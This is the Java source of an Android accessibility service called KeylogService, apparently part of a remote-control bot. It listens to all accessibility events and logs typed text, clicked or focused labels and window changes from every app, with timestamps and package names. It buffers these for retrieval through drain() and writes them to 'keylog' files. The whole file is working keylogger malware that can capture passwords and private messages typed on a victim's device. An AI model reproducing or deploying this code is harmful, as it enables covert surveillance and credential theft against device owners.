package com.example.remotebot;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Context;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.io.File;
import java.io.FileWriter;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.concurrent.ConcurrentLinkedQueue;

public class KeylogService extends AccessibilityService {

    public static volatile boolean enabled = false;
    public static final ConcurrentLinkedQueue<String> BUFFER = new ConcurrentLinkedQueue<>();
    private static final int MAX_BUFFER = 10000;

    @Override
    public void onServiceConnected() {
        AccessibilityServiceInfo info = getServiceInfo();
        if (info != null) {
            info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
            info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
            info.flags |= AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
                    | AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS
                    | AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS;
            info.notificationTimeout = 30;
            setServiceInfo(info);
        }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (!enabled || event == null) return;
        String pkg = event.getPackageName() != null ? event.getPackageName().toString() : "?";
        String time = new SimpleDateFormat("HH:mm:ss", Locale.ROOT).format(new Date());
        String entry = null;

        int type = event.getEventType();
        if (type == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            CharSequence text = event.getText() != null && !event.getText().isEmpty()
                    ? event.getText().get(0) : null;
            if (text != null && text.length() > 0) entry = time + " [" + pkg + "] TEXT: " + text;
        } else if (type == AccessibilityEvent.TYPE_VIEW_FOCUSED
                || type == AccessibilityEvent.TYPE_VIEW_CLICKED) {
            AccessibilityNodeInfo node = event.getSource();
            if (node != null) {
                CharSequence cd = node.getContentDescription();
                CharSequence txt = node.getText();
                if (txt != null && txt.length() > 0) entry = time + " [" + pkg + "] " + txt;
                else if (cd != null && cd.length() > 0) entry = time + " [" + pkg + "] (desc) " + cd;
                node.recycle();
            }
        } else if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            CharSequence cls = event.getClassName();
            if (cls != null) entry = time + " [" + pkg + "] WINDOW: " + cls;
        }

        if (entry != null) {
            BUFFER.add(entry);
            while (BUFFER.size() > MAX_BUFFER) BUFFER.poll();
        }
    }

    @Override public void onInterrupt() {}

    public static String drain() {
        StringBuilder sb = new StringBuilder();
        String line; int n = 0;
        while ((line = BUFFER.poll()) != null && n < 200) {
            sb.append(line).append("\n"); n++;
        }
        return sb.length() == 0 ? "(empty)" : sb.toString();
    }

    public static int size() { return BUFFER.size(); }

    public static File dumpToFile(Context ctx) {
        try {
            File dir = new File(ctx.getExternalFilesDir(null), "keylog");
            if (!dir.exists()) dir.mkdirs();
            File out = new File(dir, "keylog_" + System.currentTimeMillis() + ".txt");
            try (FileWriter fw = new FileWriter(out)) {
                String line;
                while ((line = BUFFER.poll()) != null) fw.write(line + "\n");
            }
            return out;
        } catch (Exception e) { return null; }
    }
}